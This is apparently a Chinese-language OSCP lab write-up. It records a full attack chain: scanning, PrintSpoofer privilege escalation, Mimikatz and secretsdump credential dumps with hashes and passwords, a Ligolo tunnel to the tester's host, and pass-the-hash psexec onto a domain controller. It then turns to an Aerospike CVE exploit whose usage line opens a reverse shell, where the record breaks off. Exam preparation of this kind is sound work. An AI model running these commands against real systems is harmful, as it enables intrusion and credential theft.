# OSCP A 靶機滲透測試紀錄

> [!info] **靶機基本資訊**
> - **平台**：OSCP Lab (Active Directory 網域與獨立主機環境)
> - **主機群與作業系統**：
>   - 外網網域主機 MS01 (192.168.x.141) - Windows Server 2019 / Windows 10
>   - 獨立主機 (192.168.x.143) - Linux (Ubuntu)
>   - 獨立主機 (192.168.x.144) - Linux (Ubuntu)
>   - 獨立主機 (192.168.x.145) - Windows
>   - 內網網域主機 MS02 (10.10.x.142 / 10.10.178.142) - Windows Server 2019
>   - 網域控制器 DC01 (10.10.x.140 / 10.10.178.140) - Windows Server 2019
> - **開始時間**：2026-07-24

---

## 🔍 偵察與外網列舉 (Reconnaissance & Enumeration)

### 1. 快速連接埠掃描 (RustScan)

```bash
┌──(kali㉿kali)-[~/Downloads]
└─$ rustscan -a 192.168.155.141
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
RustScan: Where scanning meets swagging. 😎

...........

PORT      STATE SERVICE        REASON
22/tcp    open  ssh            syn-ack ttl 125
80/tcp    open  http           syn-ack ttl 125
81/tcp    open  hosts2-ns      syn-ack ttl 125
135/tcp   open  msrpc          syn-ack ttl 125
139/tcp   open  netbios-ssn    syn-ack ttl 125
445/tcp   open  microsoft-ds   syn-ack ttl 125
3306/tcp  open  mysql          syn-ack ttl 125
3307/tcp  open  opsession-prxy syn-ack ttl 125
5040/tcp  open  unknown        syn-ack ttl 125
5985/tcp  open  wsman          syn-ack ttl 125
7680/tcp  open  pando-pub      syn-ack ttl 125
47001/tcp open  winrm          syn-ack ttl 125

...........
```
```bash
┌──(kali㉿kali)-[~/Downloads]
└─$ rustscan -a 192.168.155.143
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
RustScan: Exploring the digital landscape, one IP at a time.

..........

PORT     STATE SERVICE    REASON
21/tcp   open  ftp        syn-ack ttl 61
22/tcp   open  ssh        syn-ack ttl 61
80/tcp   open  http       syn-ack ttl 61
81/tcp   open  hosts2-ns  syn-ack ttl 61
443/tcp  open  https      syn-ack ttl 61
3000/tcp open  ppp        syn-ack ttl 61
3001/tcp open  nessus     syn-ack ttl 61
3003/tcp open  cgms       syn-ack ttl 61
3306/tcp open  mysql      syn-ack ttl 61
5432/tcp open  postgresql syn-ack ttl 61

..........
```
```bash
┌──(kali㉿kali)-[~/Downloads]
└─$ rustscan -a 192.168.155.144
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
RustScan: Where scanning meets swagging. 😎

...........

PORT   STATE SERVICE REASON
21/tcp open  ftp     syn-ack ttl 61
22/tcp open  ssh     syn-ack ttl 61
80/tcp open  http    syn-ack ttl 61

..........
```
```bash
┌──(kali㉿kali)-[~/Downloads]
└─$ rustscan -a 192.168.155.145
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports faster than you can say 'SYN ACK'

..........

PORT     STATE SERVICE       REASON
21/tcp   open  ftp           syn-ack ttl 125
80/tcp   open  http          syn-ack ttl 125
135/tcp  open  msrpc         syn-ack ttl 125
139/tcp  open  netbios-ssn   syn-ack ttl 125
445/tcp  open  microsoft-ds  syn-ack ttl 125
1978/tcp open  unisql        syn-ack ttl 125
3389/tcp open  ms-wbt-server syn-ack ttl 125

..........
```

#### RustScan 掃描摘要表

| IP | Port |
| -------- | -------- |
| 192.168.x.141 | 22,80,81,135,139,445,3306,5985 |
| 192.168.x.143 | 21,22,80,81,443,3000,3001,3003,3306,5432 |
| 192.168.x.144 | 21,22,80 |
| 192.168.x.145 | 21,80,135,139,445,3389 |

---

### 2. NXC 憑證驗證與服務探測

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc smb ip.txt -u 'Eric.Wallows' -p 'EricLikesRunning800'
SMB         192.168.155.141 445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:None)
SMB         192.168.155.141 445    MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         192.168.155.145 445    OSCP             [*] Windows 10 / Server 2019 Build 19041 x64 (name:OSCP) (domain:oscp) (signing:False) (SMBv1:None)
SMB         192.168.155.145 445    OSCP             [-] oscp\Eric.Wallows:EricLikesRunning800 STATUS_LOGON_FAILURE 
Running nxc against 4 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc ssh ip.txt -u 'Eric.Wallows' -p 'EricLikesRunning800'
SSH         192.168.155.143 22     192.168.155.143  [*] SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.4
SSH         192.168.155.144 22     192.168.155.144  [*] SSH-2.0-OpenSSH_8.9p1 Ubuntu-3
SSH         192.168.155.141 22     192.168.155.141  [*] SSH-2.0-OpenSSH_for_Windows_8.1
SSH         192.168.155.143 22     192.168.155.143  [-] Eric.Wallows:EricLikesRunning800
SSH         192.168.155.144 22     192.168.155.144  [-] Eric.Wallows:EricLikesRunning800
SSH         192.168.155.141 22     192.168.155.141  [+] Eric.Wallows:EricLikesRunning800 (Pwn3d!) with UAC - Windows - Shell access!                                                                                                  
Running nxc against 4 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc winrm ip.txt -u 'Eric.Wallows' -p 'EricLikesRunning800'
WINRM       192.168.155.141 5985   MS01             [*] Windows 10 / Server 2019 Build 19041 (name:MS01) (domain:oscp.exam)
WINRM       192.168.155.141 5985   MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
Running nxc against 4 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc rdp ip.txt -u 'Eric.Wallows' -p 'EricLikesRunning800'
RDP         192.168.155.145 3389   OSCP             [*] Windows 10 or Windows Server 2016 Build 19041 (name:OSCP) (domain:oscp) (nla:True)
RDP         192.168.155.145 3389   OSCP             [-] oscp\Eric.Wallows:EricLikesRunning800 (STATUS_LOGON_FAILURE)
Running nxc against 4 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

## 🔍 192.168.x.141 (MS01) 滲透突破與內網隧道
### 1. 網域使用者枚舉與 PrintSpoofer 特權提權

使用 ssh 登入，列出 domain user
```bash
oscp\eric.wallows@MS01 C:\Users\eric.wallows>net user /domain
The request will be processed at a domain controller for domain oscp.exam.


User accounts for \\DC01.oscp.exam                                             

-------------------------------------------------------------------------------
Administrator            Aimee.Hunt               Carol.Webb                   
celia.almeda             Chelsea.Byrne            Donna.Johnson                
Emily.Bishop             eric.wallows             Frank.Farrell                
Georgina.Begum           Guest                    Jamie.Thomas                 
Jane.Booth               Janice.Turner            Joan.North                   
john.dorian              Kenneth.Coles            krbtgt                       
Lawrence.Kay             Leonard.Morris           Linda.Patel                  
Luke.Martin              Oliver.Gray              Sandra.Craig                 
Shane.Mitchell           sql_svc                  Thomas.Robinson
tom.kinney               tom_admin                web_svc
The command completed successfully.
```
---
查詢所屬群組
```cmd
oscp\eric.wallows@MS01 C:\Users\eric.wallows>whoami /groups                    

GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ==================================================  
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group  
BUILTIN\Remote Management Users            Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group  
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group  
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group  
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group  
NT AUTHORITY\This Organization             Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group  
Authentication authority asserted identity Well-known group S-1-18-1     Mandatory group, Enabled by default, Enabled group  
Mandatory Label\High Mandatory Level       Label            S-1-16-12288
```
---
列出目前權限，發現可以使用 PrintSpoofer64 提權
```cmd
oscp\eric.wallows@MS01 C:\Users\eric.wallows>whoami /priv

PRIVILEGES INFORMATION                                                         
----------------------                                                         

Privilege Name                Description                               State  
============================= ========================================= =======
SeShutdownPrivilege           Shut down the system                      Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeUndockPrivilege             Remove computer from docking station      Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Enabled
SeTimeZonePrivilege           Change the time zone                      Enabled

oscp\eric.wallows@MS01 C:\Users\eric.wallows>powershell -c "Get-Service spooler"

Status   Name               DisplayName                           
------   ----               -----------
Running  spooler            Print Spooler
```
---
使用 PrintSpoofer64，成功提權
```cmd
oscp\eric.wallows@MS01 C:\Users\eric.wallows>.\PrintSpoofer64.exe -i -c powershell.exe
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Try the new cross-platform PowerShell https://aka.ms/pscore6

PS C:\Windows\system32> whoami
nt authority\system
```
---
---

### 2. Mimikatz / Secretsdump 憑證轉儲
丟入 mimikatz 執行，找到 credential
```powershell
PS C:\Users\eric.wallows> .\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # privilege::debug
Privilege '20' OK

mimikatz(commandline) # sekurlsa::logonpasswords

.........

        msv :
         [00000003] Primary
Username : celia.almeda
Domain   : OSCP
NTLM     : e728ecbadfb02f51ce8eed753f3ff3fd
SHA1     : 8cb61017910862af238631bf7aaae38df64998cd
DPAPI    : f3ad0317c20e905dd62889dd51e7c52f

........

        msv :
         [00000003] Primary
Username : Mary.Williams
Domain   : MS01
NTLM     : 9a3121977ee93af56ebd0ef4f527a35e
SHA1     : 4b1beca6645e6c3edb991248bcd992ec2a90fbb5
```
    
> [!NOTE]
> 或是先找 Administrator，再以 `impacket-secretsdump` 轉儲。
    
```powershell
PS C:\Users\eric.wallows> .\mimikatz.exe "privilege::debug" "lsadump::sam" exit                                               

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # privilege::debug
Privilege '20' OK

mimikatz(commandline) # lsadump::sam

..........

User : Administrator
  Hash NTLM: 3c4495bbd678fac8c9d218be4f2bbc7b

.........
```
---
kali 執行 `impacket-secretsdump`
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ impacket-secretsdump Administrator@192.168.218.141 -hashes :3c4495bbd678fac8c9d218be4f2bbc7b
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xa5403534b0978445a2df2d30d19a7980
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)

.......

[*] DefaultPassword 
oscp.exam\celia.almeda:7k8XHk3dMtmpnC7

.......

[*] _SC_wampapache64 
Mary.Williams:69jHwjGN2bPQFvJ

.......
```
---
---

### 3. 搭建內網穿透隧道 (Ligolo-NG)
架設 ligolo

```powershell
PS C:\Users\eric.wallows> .\agent.exe -connect 192.168.45.156:11601 -ignore-cert
time="2026-06-01T23:38:36-07:00" level=warning msg="warning, certificate validation disabled"
time="2026-06-01T23:38:36-07:00" level=info msg="Connection established" addr="192.168.45.156:11601"
```

```bash
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ sudo ./proxy -selfcert

INFO[0000] Loading configuration file ligolo-ng.yaml    
WARN[0000] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC! 
INFO[0000] Listening on 0.0.0.0:11601                   
__    _             __                       
/ /   (_)___ _____  / /___        ____  ____ _                                                                             
/ /   / / __ `/ __ \/ / __ \______/ __ \/ __ `/                                                                             
/ /___/ / /_/ / /_/ / / /_/ /_____/ / / / /_/ /                                                                              
/_____/_/\__, /\____/_/\____/     /_/ /_/\__, /                                                                               
/____/                          /____/                                                                                

Made in France ♥            by @Nicocha30!                                                                                  
Version: 0.8.3                                                                                                              

ligolo-ng » INFO[0049] Agent joined.                                 id=005056ab35af name="OSCP\\MS01$@MS01" remote="192.168.218.141:51626"
ligolo-ng » session
? Specify a session : 1 - OSCP\MS01$@MS01 - 192.168.218.141:51626 - 005056ab35af
[Agent : OSCP\MS01$@MS01] » start
INFO[0094] Starting tunnel to OSCP\MS01$@MS01 (005056ab35af)
```

```bash
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ sudo ip tuntap add dev ligolo mode tun     

┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ sudo ip link set ligolo up                 

┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ sudo ip route add 10.10.178.0/24 dev ligolo
```

## 👑 網域控制器接管 (DC Compromise)

### 1. 內網偵察與 MS02 橫向移動 (10.10.178.142)
```bash
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ rustscan -a 10.10.178.140
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
I scanned ports so fast, even my computer was surprised.

...........

PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 64
88/tcp    open  kerberos-sec     syn-ack ttl 64
135/tcp   open  msrpc            syn-ack ttl 64
139/tcp   open  netbios-ssn      syn-ack ttl 64
389/tcp   open  ldap             syn-ack ttl 64
445/tcp   open  microsoft-ds     syn-ack ttl 64
464/tcp   open  kpasswd5         syn-ack ttl 64
593/tcp   open  http-rpc-epmap   syn-ack ttl 64
636/tcp   open  ldapssl          syn-ack ttl 64
3268/tcp  open  globalcatLDAP    syn-ack ttl 64
3269/tcp  open  globalcatLDAPssl syn-ack ttl 64
5985/tcp  open  wsman            syn-ack ttl 64
9389/tcp  open  adws             syn-ack ttl 64

..........
```
```bash
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ rustscan -a 10.10.178.142
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
I don't always scan ports, but when I do, I prefer RustScan.

...........

PORT      STATE SERVICE      REASON
135/tcp   open  msrpc        syn-ack ttl 64
139/tcp   open  netbios-ssn  syn-ack ttl 64
445/tcp   open  microsoft-ds syn-ack ttl 64
1433/tcp  open  ms-sql-s     syn-ack ttl 64
5040/tcp  open  unknown      syn-ack ttl 64
5985/tcp  open  wsman        syn-ack ttl 64
47001/tcp open  winrm        syn-ack ttl 64

...........
```
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ nxc smb 10.10.x.0 -u 'Mary.Williams' -p 69jHwjGN2bPQFvJ                  
SMB         10.10.178.140   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:oscp.exam) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.10.178.142   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:oscp.exam) (signing:False) (SMBv1:None)
SMB         10.10.178.140   445    DC01             [-] oscp.exam\Mary.Williams:69jHwjGN2bPQFvJ STATUS_LOGON_FAILURE 
SMB         10.10.178.142   445    MS02             [-] oscp.exam\Mary.Williams:69jHwjGN2bPQFvJ STATUS_LOGON_FAILURE 
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
                                                                                                                              
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ nxc winrm 10.10.x.0 -u 'Mary.Williams' -p 69jHwjGN2bPQFvJ
WINRM       10.10.178.140   5985   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) 
WINRM       10.10.178.142   5985   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) 
WINRM       10.10.178.140   5985   DC01             [-] oscp.exam\Mary.Williams:69jHwjGN2bPQFvJ
WINRM       10.10.178.142   5985   MS02             [-] oscp.exam\Mary.Williams:69jHwjGN2bPQFvJ
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ nxc smb 10.10.x.0 -u 'celia.almeda' -p 7k8XHk3dMtmpnC7
SMB         10.10.178.142   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:oscp.exam) (signing:False) (SMBv1:None)
SMB         10.10.178.140   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:oscp.exam) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.10.178.142   445    MS02             [+] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 
SMB         10.10.178.140   445    DC01             [+] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
                                                                                                                              
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ nxc winrm 10.10.x.0 -u 'celia.almeda' -p 7k8XHk3dMtmpnC7
WINRM       10.10.178.140   5985   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) 
WINRM       10.10.178.142   5985   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) 
WINRM       10.10.178.140   5985   DC01             [-] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7
WINRM       10.10.178.142   5985   MS02             [+] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 (Pwn3d!)
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```
---
使用 `evil-winrm` 登入
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ evil-winrm -i 10.10.178.142 -u 'celia.almeda' -p 7k8XHk3dMtmpnC7               

Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline                                                                                                                            

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\celia.almeda\Documents>
```
---
查詢所屬群組，沒有提權點
```powershell
*Evil-WinRM* PS C:\Users\celia.almeda\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State
============================= ==================================== =======
SeShutdownPrivilege           Shut down the system                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
SeUndockPrivilege             Remove computer from docking station Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Enabled
SeTimeZonePrivilege           Change the time zone                 Enabled
```
---
查詢敏感檔案，發現 `SAM`、`SYSTEM`
```powershell
*Evil-WinRM* PS C:\Users\celia.almeda\Documents> ls C:\ -file -i SAM,SYSTEM,SECURITY,*.save -r -ea 0



    Directory: C:\windows.old\Windows\System32


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          4/4/2022   6:00 AM          57344 SAM
-a----          4/4/2022   6:00 AM       11636736 SYSTEM
```
---
將檔案下載到 kali ，進行破解，發現 credential，其中 `tom_admin` 為 domain user
```powershell
*Evil-WinRM* PS C:\Users\celia.almeda\Documents> cd C:\windows.old\Windows\System32
*Evil-WinRM* PS C:\windows.old\Windows\System32> download SAM

Info: Downloading C:\windows.old\Windows\System32\SAM to SAM

Info: Download successful!
*Evil-WinRM* PS C:\windows.old\Windows\System32> download SYSTEM

Info: Downloading C:\windows.old\Windows\System32\SYSTEM to SYSTEM

Info: Download successful!
```
    
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ impacket-secretsdump -sam SAM -system SYSTEM LOCAL                             
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x8bca2f7ad576c856d79b7111806b533d
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:acbb9b77c62fdd8fe5976148a933177a:::
tom_admin:1001:aad3b435b51404eeaad3b435b51404ee:4979d69d4ca66955c075c41cf45f24dc:::
Cheyanne.Adams:1002:aad3b435b51404eeaad3b435b51404ee:b3930e99899cb55b4aefef9a7021ffd0:::
David.Rhys:1003:aad3b435b51404eeaad3b435b51404ee:9ac088de348444c71dba2dca92127c11:::
Mark.Chetty:1004:aad3b435b51404eeaad3b435b51404ee:92903f280e5c5f3cab018bd91b94c771:::
[*] Cleaning up... 
```
---
使用 `nxc` 測試 `tom_admin` 是否能橫向，發現 `tom_admin` 可以登入 DC
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ nxc smb 10.10.x.0 -u 'tom_admin' -H 4979d69d4ca66955c075c41cf45f24dc
SMB         10.10.178.140   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:oscp.exam) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.10.178.142   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:oscp.exam) (signing:False) (SMBv1:None)
SMB         10.10.178.140   445    DC01             [+] oscp.exam\tom_admin:4979d69d4ca66955c075c41cf45f24dc (Pwn3d!)
SMB         10.10.178.142   445    MS02             [+] oscp.exam\tom_admin:4979d69d4ca66955c075c41cf45f24dc (Pwn3d!)
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

---
---
### 2. 接管網域控制器 DC01 (10.10.178.140)
使用 `impacket-psexec` 成功登入 DC
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ impacket-psexec tom_admin@10.10.178.140 -hashes :4979d69d4ca66955c075c41cf45f24dc
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on 10.10.178.140.....
[*] Found writable share ADMIN$
[*] Uploading file lDztEIWu.exe
[*] Opening SVCManager on 10.10.178.140.....
[*] Creating service EyBN on 10.10.178.140.....
[*] Starting service EyBN.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.2746]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32> whoami
nt authority\system
```
---
尋找 proof.txt
```powershell
C:\Windows\system32> powershell -c "ls C:\users -file -i proof.txt -r -ea 0"


    Directory: C:\users\Administrator\Desktop


Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
-a----         6/1/2026  11:24 PM             34 proof.txt
```

## 🔍 獨立主機滲透突破
### 192.168.x.143 (Linux)

#### 1. 偵察與 Aerospike UDF 漏洞利用 (CVE-2020-13151 RCE)
使用 `feroxbuster` 對目錄爆破
```bash
┌──(kali㉿kali)-[~/Downloads]
└─$ feroxbuster --url http://192.168.218.143/ -t 50 -s 200

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://192.168.218.143/
 🚩  In-Scope Url          │ 192.168.218.143
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 👌  Status Codes          │ [200]
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
200      GET       15l       74w     6147c http://192.168.218.143/icons/ubuntu-logo.png
200      GET       74l      180w     2388c http://192.168.218.143/themes/default/js/pico.js
200      GET       83l      223w     4024c http://192.168.218.143/404
200      GET       85l      500w     5830c http://192.168.218.143/sub/page
200      GET      375l      964w    10918c http://192.168.218.143/
200      GET      246l     3452w    27688c http://192.168.218.143/theme
200      GET      506l     3886w    33888c http://192.168.218.143/index
200      GET       85l      503w     5853c http://192.168.218.143/sub/index
200      GET       85l      503w     5853c http://192.168.218.143/sub
200      GET      506l     3886w    33888c http://192.168.218.143/0
200      GET        1l        1w      178c http://192.168.218.143/api/heartbeat
```
---
在 `/api/heartbeat` 目錄，發現服務 `aerospike`
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ curl http://192.168.218.143/api/heartbeat   
[{"serviceName":"mysql","status":"online"},{"serviceName":"postgres","status":"online"},{"serviceName":"aerospike","status":"online"},{"serviceName":"OpenSSH","status":"online"}] 
```
---
搜尋相關 CVE，找到 CVE-2020-13151。

![](image/Pasted%20image%2020260724034530.png)

---
使用 POC，發現缺少套件 `aerospike`
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ ls ./CVE-2020-13151/
CVE-2020-13151.py  poc.lua

┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ python3 ./CVE-2020-13151/CVE-2020-13151.py 
Traceback (most recent call last):
  File "/home/kali/Desktop/OSCP A/./CVE-2020-13151/CVE-2020-13151.py", line 9, in <module>
    import aerospike
ModuleNotFoundError: No module named 'aerospike'
```
---
建立虛擬環境，下載相關套件
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ python3 -m venv aeroenv

┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ source aeroenv/bin/activate

┌──(aeroenv)─(kali㉿kali)-[~/Desktop/OSCP A]
└─$ pip install aerospike
Collecting aerospike
  Using cached aerospike-19.2.1-cp313-cp313-manylinux_2_28_x86_64.whl.metadata (5.4 kB)
Using cached aerospike-19.2.1-cp313-cp313-manylinux_2_28_x86_64.whl (6.2 MB)
Installing collected packages: aerospike
Successfully installed aerospike-19.2.1

┌──(aeroenv)─(kali㉿kali)-[~/Desktop/OSCP A]
└─$ python3 ./CVE-2020-13151/CVE-2020-13151.py 
[+] usage examples:
./CVE-2020-13151/CVE-2020-13151.py --ahost 10.11.12.13 --pythonshell --lhost=10.0.0.1 --lport=8000
... or ... 
